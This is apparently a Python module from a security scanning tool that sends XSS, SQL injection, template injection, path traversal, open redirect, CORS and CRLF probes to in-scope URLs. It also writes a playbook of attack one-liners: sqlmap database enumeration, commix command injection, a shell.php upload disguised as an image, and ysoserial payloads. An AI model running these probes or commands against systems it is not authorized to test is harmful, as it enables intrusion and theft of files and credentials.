"""Vulnerability probes over collected URLs, direct URL testing and playbook.

Probes are single-request checks unless marked deep. They run only on hosts
inside the target scope. Categories follow the local playbooks in *.md.
"""
import os
import json
import re
import ssl
import time
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor, as_completed
from difflib import SequenceMatcher
from urllib.parse import parse_qsl, quote, urlsplit, urlunsplit

from recon_wizard.payload_corpus import sample, sample_penlist

TIMEOUT = 8
MAX_BODY = 200_000
CANARY = "rw-canary.invalid"
UA = "Mozilla/5.0 ReconWizard"
_CTX = ssl._create_unverified_context()
_STATIC = re.compile(r"\.(?:png|jpe?g|gif|svg|ico|css|woff2?|ttf|eot|mp4|pdf|zip|gz)$", re.I)
_SQL_ERRORS = (
    "SQL syntax", "mysql_fetch", "ORA-01756", "ORA-00933", "PostgreSQL",
    "SQLite", "unclosed quotation mark", "quoted string not properly terminated",
    "Incorrect syntax near", "SQLSTATE",
)
_OAUTH_PATH = re.compile(r"oauth|authorize|/auth(?:/|$)", re.I)
_SERIAL = (
    ("java", re.compile(r"^rO0[A-Za-z0-9+/=]{8,}")),
    ("dotnet", re.compile(r"^AAEAAAD")),
    ("php", re.compile(r'O:\d+:"[A-Za-z_\\]+":\d+:\{')),
    ("pickle", re.compile(r"^gASV[A-Za-z0-9+/=]{8,}")),
)

VULN_CATEGORIES = {
    "xss": "Reflected parameter (XSS candidate)",
    "html_injection": "HTML injection (raw tag reflection)",
    "ssrf": "Server-side request forgery (manual validation)",
    "rce": "Command injection (manual validation)",
    "graphql": "GraphQL endpoint (manual introspection)",
    "sqli": "SQL injection (error / boolean)",
    "ssti": "Server-side template injection",
    "lfi": "Local file inclusion",
    "open_redirect": "Open redirect",
    "cors": "CORS misconfiguration",
    "crlf": "CRLF header injection",
    "oauth": "OAuth redirect_uri / state / PKCE",
    "deserialization": "Serialized data fingerprint",
    "ssrf": "Server-side request forgery (manual validation)",
    "rce": "Command injection (manual validation)",
    "graphql": "GraphQL endpoint (manual introspection)",
}

IDOR_PARAMS = {
    "id", "uid", "user", "user_id", "userid", "account", "account_id", "order",
    "order_id", "invoice", "invoice_id", "doc", "document", "file", "file_id",
    "uuid", "guid", "pid", "num", "no", "key", "profile", "member",
}
LFI_PARAMS = {
    "file", "filename", "document", "folder", "root", "path", "pg", "style", "pdf",
    "template", "include", "page", "view", "dir", "download", "load", "read", "src",
}
SSRF_PARAMS = {
    "url", "uri", "dest", "destination", "redirect", "proxy", "fetch", "webhook",
    "callback", "next", "target", "host", "site", "link", "image", "img", "src",
    "domain", "port", "remote", "service", "feed",
}
RCE_PARAMS = {
    "cmd", "exec", "command", "execute", "ping", "query", "jump", "code", "shell",
    "run", "system", "cmdline", "process", "host", "ip",
}
RACE_WORDS = (
    "coupon", "redeem", "claim", "vote", "like", "follow", "checkout", "withdraw",
    "transfer", "approve", "invite", "register", "booking", "reserve", "refund",
)
UPLOAD_WORDS = ("upload", "attachment", "avatar", "import", "file-upload")
_GRAPHQL_PATH = re.compile(r"graphql|/gql(?:/|$)", re.I)


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    """Return 3xx as a response so Location can be inspected."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


_OPENER = urllib.request.build_opener(_NoRedirect)


def _fetch_timed(url, headers=None):
    """Return (status, headers, body, seconds) or None on transport error."""
    req = urllib.request.Request(url, headers={"User-Agent": UA})
    for key, value in (headers or {}).items():
        req.add_header(key, value)
    start = time.monotonic()
    try:
        with _OPENER.open(req, timeout=TIMEOUT) as r:
            return r.status, r.headers, r.read(MAX_BODY), time.monotonic() - start
    except urllib.error.HTTPError as e:
        body = e.read(MAX_BODY) if e.fp else b""
        return e.code, e.headers, body, time.monotonic() - start
    except (urllib.error.URLError, OSError, ValueError):
        return None


def _fetch(url, headers=None):
    """Return (status, headers, body) or None on transport error."""
    res = _fetch_timed(url, headers)
    return res[:3] if res else None


def in_scope(host, target):
    host = (host or "").lower().rstrip(".")
    return host == target or host.endswith("." + target)


def inject(url, payload, param=None, safe=""):
    """Replace the value of one query parameter with payload."""
    parts = urlsplit(url)
    if not parts.query:
        return None
    enc = quote(payload, safe=safe)
    name = re.escape(param) if param else r"[^=&]+"
    new_query, n = re.subn(
        r"(^|&)(" + name + r")=([^&]*)",
        lambda m: m.group(1) + m.group(2) + "=" + enc,
        parts.query, count=1)
    if not n:
        return None
    return urlunsplit((parts.scheme, parts.netloc, parts.path, new_query, ""))


def urls_with_params(path, target, limit=150):
    """Read URLs that are in scope, have query params and are not static files."""
    seen, out = set(), []
    if not os.path.exists(path):
        return out
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            url = line.strip()
            if url in seen or not url.lower().startswith(("http://", "https://")):
                continue
            parts = urlsplit(url)
            if not in_scope(parts.hostname, target) or _STATIC.search(parts.path):
                continue
            if not [k for k, _ in parse_qsl(parts.query, keep_blank_values=True) if k]:
                continue
            seen.add(url)
            out.append(url)
            if len(out) >= limit:
                break
    return out


def _ratio(a, b):
    return SequenceMatcher(None, a, b).ratio()


def probe_xss(url, deep=False, param=None):
    token = "rwcanary7f3a"
    baseline = _fetch(url)
    if not baseline or token in baseline[2].decode("utf-8", "replace"):
        return None
    payloads = [token] + ([token + '"><script>alert(1)</script>'] if deep else [])
    if deep:
        payloads += (list(sample("xss", url, 10)) + list(sample("polyglot", url, 4))
                     + list(sample_penlist("xss_pen", url, 8)))
    for payload in payloads:
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if not res:
            continue
        body = res[2].decode("utf-8", "replace")
        needle = token if token in payload else payload.strip()[:48]
        idx = body.find(needle)
        if idx < 0:
            continue
        window = body[max(0, idx - 80):idx + len(needle) + 40].lower()
        if "<script" in window:
            where = "script context"
        elif re.search(r"=[\"'][^\"']*$", window):
            where = "attribute context"
        else:
            where = "html body"
        return f"reflected in {where} (payload: {payload[:24]})"
    return None


def probe_html_injection(url, deep=False, param=None):
    marker = "rwhcanary"
    baseline = _fetch(url)
    if not baseline or marker in baseline[2].decode("utf-8", "replace"):
        return None
    payloads = [f"<h1>{marker}</h1>"]
    if deep:
        payloads += [f"<h2>{marker}</h2>", f"<marquee>{marker}</marquee>",
                     f"<details open>{marker}</details>", f"<svg>{marker}</svg>"]
    for payload in payloads:
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if res and payload in res[2].decode("utf-8", "replace"):
            return f"raw HTML reflected: {payload}"
    return None


def probe_sqli(url, deep=False, param=None):
    baseline = _fetch(url)
    if not baseline:
        return None
    base_body = baseline[2].decode("utf-8", "replace")
    for payload in ["rw'", 'rw"'] + (["rw')"] if deep else []):
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if not res:
            continue
        body = res[2].decode("utf-8", "replace")
        hit = next((sig for sig in _SQL_ERRORS if sig.lower() in body.lower()), None)
        if hit:
            return f"SQL error signature: {hit}"
    # boolean-based: stable baseline, true/false payloads differ
    second = _fetch(url)
    if not second or _ratio(base_body, second[2].decode("utf-8", "replace")) < 0.98:
        return None
    bodies = {}
    for label, payload in (("true", "rw' AND '1'='1"), ("false", "rw' AND '1'='2")):
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if not res:
            return None
        bodies[label] = res[2].decode("utf-8", "replace").replace(payload, "")
    if _ratio(bodies["true"], bodies["false"]) < 0.95 and _ratio(bodies["true"], base_body) > 0.95:
        return "boolean-based: true/false responses differ, true matches baseline"
    return None


def probe_ssti(url, deep=False, param=None):
    baseline = _fetch(url)
    if not baseline:
        return None
    base_body = baseline[2].decode("utf-8", "replace")
    payloads = [
        ("Jinja/Twig", "{{1337*7}}", "9359"),
        ("Freemarker/Spring", "${1337*7}", "9359"),
        ("ERB/EJS", "<%= 1337*7 %>", "9359"),
        ("Ruby", "#{1337*7}", "9359"),
    ]
    if deep:
        payloads.append(("Jinja string", "{{7*'7'}}", "7777777"))
    for engine, payload, marker in payloads:
        if marker in base_body:
            continue
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if res and marker in res[2].decode("utf-8", "replace"):
            return f"{engine} evaluated {payload} -> {marker}"
    return None


def probe_lfi(url, deep=False, param=None):
    payloads = [
        ("unix", "../../../../../../etc/passwd", "root:x:0:0"),
        ("php-filter", "php://filter/convert.base64-encode/resource=index.php", "PD9waHA"),
    ]
    if deep:
        payloads += [
            ("unix bypass", "....//....//....//....//etc/passwd", "root:x:0:0"),
            ("windows", "..\\..\\..\\..\\windows\\win.ini", "[extensions]"),
        ]
    for label, payload, marker in payloads:
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if res and marker in res[2].decode("utf-8", "replace"):
            return f"{label}: {payload} -> {marker}"
    if deep:
        markers = ("root:x:0:0", "[extensions]", "[boot loader]",
                   "DB_PASSWORD=", "BEGIN RSA PRIVATE KEY")
        payloads = list(sample("lfi", url, 12)) + list(sample_penlist("lfi_pen", url, 12))
        for payload in payloads:
            test = inject(url, payload, param)
            res = _fetch(test) if test else None
            if not res:
                continue
            body = res[2].decode("utf-8", "replace")
            hit = next((m for m in markers if m in body), None)
            if hit:
                return f"corpus: {payload[:60]} -> {hit}"
    return None


def probe_open_redirect(url, deep=False, param=None):
    payloads = ["https://" + CANARY + "/"] + (
        ["//" + CANARY + "/", "https:" + CANARY + "/", "/\\/" + CANARY + "/"] if deep else []
    )
    if deep:
        payloads += [item.replace("google.com", CANARY) for item in sample("redirect", url, 12)]
        payloads += [item.replace("target.com", urlsplit(url).hostname or "target.com")
                     for item in sample_penlist("redirect_pen", url, 12)]
    for payload in payloads:
        if payload.startswith("/"):
            parts = urlsplit(url)
            encoded = quote(payload, safe="/%\\:")
            test = re.sub(
                r"([?&])([^=&]+)=([^&]*)",
                lambda m: m.group(1) + m.group(2) + "=" + encoded,
                urlunsplit((parts.scheme, parts.netloc, parts.path, parts.query, "")),
                count=1,
            )
        else:
            test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if not res:
            continue
        code, headers, _ = res
        loc = headers.get("Location", "") if headers else ""
        if 300 <= code < 400 and (urlsplit(loc).hostname or "").endswith(CANARY):
            return f"HTTP {code} Location: {loc}"
    return None


def probe_cors(url, deep=False, param=None):
    origins = ["https://" + CANARY]
    if deep:
        host = (urlsplit(url).hostname or "target").replace(".", "-")
        origins += ["null", f"https://{host}.{CANARY}", f"https://{CANARY}{host}",
                    f"https://{CANARY}.{host}"]
    for origin in origins:
        res = _fetch(url, headers={"Origin": origin})
        if not res:
            continue
        headers = res[1]
        allow = headers.get("Access-Control-Allow-Origin", "") if headers else ""
        creds = headers.get("Access-Control-Allow-Credentials", "") if headers else ""
        if (origin == "null" and allow == "null") or CANARY in allow:
            return f"Origin {origin} -> ACAO: {allow}; credentials: {creds or 'no'}"
    return None


def probe_crlf(url, deep=False, param=None):
    payloads = ["rw\r\nX-Rw-Canary: 1"] + (["rw\nX-Rw-Canary: 2"] if deep else [])
    for payload in payloads:
        test = inject(url, payload, param)
        res = _fetch(test) if test else None
        if res and res[1] and res[1].get("X-Rw-Canary"):
            return "injected response header X-Rw-Canary"
    return None


def probe_oauth(url, deep=False, param=None):
    parts = urlsplit(url)
    query = dict(parse_qsl(parts.query, keep_blank_values=True))
    if "redirect_uri" not in query and not _OAUTH_PATH.search(parts.path):
        return None
    notes = []
    name = param or "redirect_uri"
    test = inject(url, "https://" + CANARY + "/", name)
    res = _fetch(test) if test else None
    if res and 300 <= res[0] < 400:
        loc = res[1].get("Location", "") if res[1] else ""
        if (urlsplit(loc).hostname or "").endswith(CANARY):
            notes.append(f"redirect_uri accepted attacker host ({loc})")
    if "response_type" in query:
        if "state" not in query:
            notes.append("info: state parameter missing")
        if query.get("response_type") == "token":
            notes.append("info: implicit flow (response_type=token)")
        elif "code_challenge" not in query:
            notes.append("info: authorization code without PKCE")
    return "; ".join(notes) or None


def probe_deserialization(url, deep=False, param=None):
    for name, value in parse_qsl(urlsplit(url).query, keep_blank_values=True):
        for lang, rx in _SERIAL:
            if rx.search(value):
                return f"{lang} serialized value in parameter '{name}'"
    return None


PROBES = (
    ("xss", probe_xss),
    ("html_injection", probe_html_injection),
    ("sqli", probe_sqli),
    ("ssti", probe_ssti),
    ("lfi", probe_lfi),
    ("open_redirect", probe_open_redirect),
    ("cors", probe_cors),
    ("crlf", probe_crlf),
    ("oauth", probe_oauth),
    ("deserialization", probe_deserialization),
)


def check_url(url, categories=None, deep=False, param=None):
    """Run selected probes against one URL. Return list of (category, evidence)."""
    hits = []
    for name, probe in PROBES:
        if categories and name not in categories:
            continue
        try:
            evidence = probe(url, deep, param)
        except Exception:  # a broken target must not stop the scan
            evidence = None
        if evidence:
            hits.append((name, evidence))
    return hits


def run_checks(urls, out_path, categories=None, deep=False, param=None,
               concurrency=8, on_progress=None, interrupt_event=None, resume=False):
    """Probe URLs and checkpoint each completed URL's findings to disk."""
    counts, hits = {}, []
    progress_path = out_path + ".progress.json"
    os.makedirs(os.path.dirname(os.path.abspath(progress_path)), exist_ok=True)
    completed_urls = set()
    if not resume:
        fd, temp = __import__("tempfile").mkstemp(prefix=".progress-", dir=os.path.dirname(os.path.abspath(progress_path)))
        with os.fdopen(fd, "w", encoding="utf-8") as progress:
            json.dump([], progress)
            progress.flush()
            os.fsync(progress.fileno())
        os.replace(temp, progress_path)
    if resume and os.path.exists(progress_path):
        try:
            with open(progress_path, encoding="utf-8") as f:
                completed_urls = set(json.load(f))
        except (OSError, ValueError, TypeError):
            completed_urls = set()
    urls = list(dict.fromkeys(url for url in urls if url not in completed_urls))
    if not urls:
        if not os.path.exists(out_path):
            with open(out_path, "w", encoding="utf-8") as f:
                f.write("# Safe probe results. Verify manually before reporting.\n")
        return {"counts": counts, "hits": 0}
    existing = set()
    if resume and os.path.exists(out_path):
        with open(out_path, encoding="utf-8", errors="replace") as f:
            existing = {line.strip() for line in f if line.strip() and not line.startswith("#")}
    out = open(out_path, "a" if resume else "w", encoding="utf-8")
    if not resume or not os.path.exists(out_path) or os.path.getsize(out_path) == 0:
        out.write("# Safe probe results. Verify manually before reporting.\n")
        out.flush()
    with ThreadPoolExecutor(max_workers=concurrency) as pool:
        futures = {pool.submit(check_url, u, categories, deep, param): u for u in urls}
        try:
            completed = as_completed(futures)
            for i, future in enumerate(completed, 1):
                if interrupt_event is not None and interrupt_event.is_set():
                    for pending in futures:
                        pending.cancel()
                    raise KeyboardInterrupt
                url = futures[future]
                for name, evidence in future.result():
                    counts[name] = counts.get(name, 0) + 1
                    hits.append((name, url, evidence))
                    line = f"[{name}] {url} | {evidence}"
                    if line not in existing:
                        out.write(line + "\n")
                        existing.add(line)
                out.flush()
                if on_progress:
                    on_progress(i, len(urls), url)
                completed_urls.add(url)
                fd, temp = __import__("tempfile").mkstemp(prefix=".progress-", dir=os.path.dirname(os.path.abspath(progress_path)))
                try:
                    with os.fdopen(fd, "w", encoding="utf-8") as progress:
                        json.dump(sorted(completed_urls), progress)
                        progress.flush()
                        os.fsync(progress.fileno())
                    os.replace(temp, progress_path)
                except BaseException:
                    try:
                        os.unlink(temp)
                    except OSError:
                        pass
                    raise
        except KeyboardInterrupt:
            for future in futures:
                future.cancel()
            out.close()
            raise
    out.close()
    return {"counts": counts, "hits": len(hits)}


def classify_targets(path, target, limit=500):
    """Group URLs into manual-test classes (IDOR, LFI, SSRF, RCE, GraphQL, ...)."""
    groups = {
        "idor": [], "lfi": [], "ssrf": [], "rce": [], "graphql": [],
        "race_condition": [], "upload": [], "deserialization": [],
    }
    seen = set()
    if not os.path.exists(path):
        return groups
    with open(path, encoding="utf-8", errors="replace") as f:
        for line in f:
            url = line.strip()
            if url in seen or not url.lower().startswith(("http://", "https://")):
                continue
            parts = urlsplit(url)
            if not in_scope(parts.hostname, target):
                continue
            seen.add(url)
            params = {k.lower() for k, _ in parse_qsl(parts.query, keep_blank_values=True)}
            lowered = (parts.path + "?" + parts.query).lower()
            if params & IDOR_PARAMS:
                groups["idor"].append(url)
            if params & LFI_PARAMS:
                groups["lfi"].append(url)
            if params & SSRF_PARAMS:
                groups["ssrf"].append(url)
            if params & RCE_PARAMS:
                groups["rce"].append(url)
            if _GRAPHQL_PATH.search(parts.path):
                groups["graphql"].append(url)
            if any(word in lowered for word in RACE_WORDS):
                groups["race_condition"].append(url)
            if any(word in lowered for word in UPLOAD_WORDS):
                groups["upload"].append(url)
            if any(rx.search(v) for _, v in parse_qsl(parts.query, keep_blank_values=True)
                   for _, rx in _SERIAL):
                groups["deserialization"].append(url)
            if len(seen) >= limit:
                break
    return groups


def write_targets(path, groups):
    with open(path, "w", encoding="utf-8") as f:
        f.write("# Manual test targets grouped by class. Verify with an authorized account.\n")
        for name, urls in groups.items():
            if urls:
                f.write(f"\n## {name} ({len(urls)})\n")
                f.write("".join(u + "\n" for u in sorted(set(urls))))
    return sum(len(set(v)) for v in groups.values())


def write_findings(path, nuclei_path, vuln_path):
    """Merge Nuclei hits and probe candidates into one findings file."""
    lines = []
    for prefix, source in (("nuclei", nuclei_path), ("probe", vuln_path)):
        if not source or not os.path.exists(source):
            continue
        with open(source, encoding="utf-8", errors="replace") as f:
            for line in f:
                line = line.strip()
                if line and not line.startswith("#"):
                    lines.append(f"[{prefix}] {line}")
    if not lines:
        return []
    with open(path, "w", encoding="utf-8") as f:
        f.write("# Findings from Nuclei and safe probes. Verify before reporting.\n")
        f.write("".join(line + "\n" for line in lines))
    return lines


def write_playbook(path, urls, target):
    """Write urls file + one-liner commands adapted from 0xPugal/One-Liners."""
    urls_path = os.path.join(os.path.dirname(path) or ".", "vuln_urls.txt")
    with open(urls_path, "w", encoding="utf-8") as f:
        f.write("".join(u + "\n" for u in urls))
    cmds = f"""# ReconWizard one-liner playbook for {target}
# Source: https://github.com/0xPugal/One-Liners + local *.md playbooks
# Run only against assets you are authorized to test. POSIX shell (WSL/Git Bash).
# Run from this directory; URL list: {os.path.basename(urls_path)} ({len(urls)} URLs with parameters)

## XSS (reflection check)
cat vuln_urls.txt | qsreplace '"><script>alert(1)</script>' | httpx -silent -mc 200 -mr '<script>alert(1)</script>'

## XSS (dalfox)
dalfox file vuln_urls.txt --blind YOUR.xss.ht --worker 50

## SQL injection (sqlmap)
sqlmap -m vuln_urls.txt --batch --random-agent --level 3 --risk 2 --dbs

## SQL injection (time-based, manual)
sqlmap -m vuln_urls.txt --batch --random-agent --technique=T --time-sec=5

## SSTI (manual)
cat vuln_urls.txt | qsreplace '{{1337*7}}' | httpx -silent -mr '9359'

## LFI (manual)
cat vuln_urls.txt | qsreplace '../../../../../../etc/passwd' | httpx -silent -mc 200 -mr 'root:x:0:0'

## Open redirect
while read u; do curl -s -o /dev/null -w '%{{http_code}} %{{redirect_url}}\\n' "$u"; done < vuln_urls.txt

## SSRF
cat vuln_urls.txt | qsreplace 'http://{CANARY}/' | httpx -silent -fr -mc 200

## CORS
while read u; do curl -s -I -H 'Origin: https://{CANARY}' "$u" | grep -i 'access-control-allow-origin'; done < vuln_urls.txt

## RCE / command injection (commix)
commix --batch --url https://{target}/?cmd=1

## Request smuggling (manual)
python3 smuggler.py -u https://{target}/

## Race condition (parallel, authorized only)
xargs -P 20 -n 1 curl -s -o /dev/null -X POST < vuln_targets.txt

## IDOR (two accounts, replace cookies)
ffuf -u https://{target}/api/FUZZ -w ids.txt -H 'Cookie: sessionA=...' -mc 200

## File upload (manual)
curl -F 'file=@shell.php;type=image/jpeg' https://{target}/upload

## Deserialization (manual, ysoserial)
java -jar ysoserial.jar CommonsCollections6 'id' | base64 -w0
"""
    with open(path, "w", encoding="utf-8") as f:
        f.write(cmds)
    return urls_path
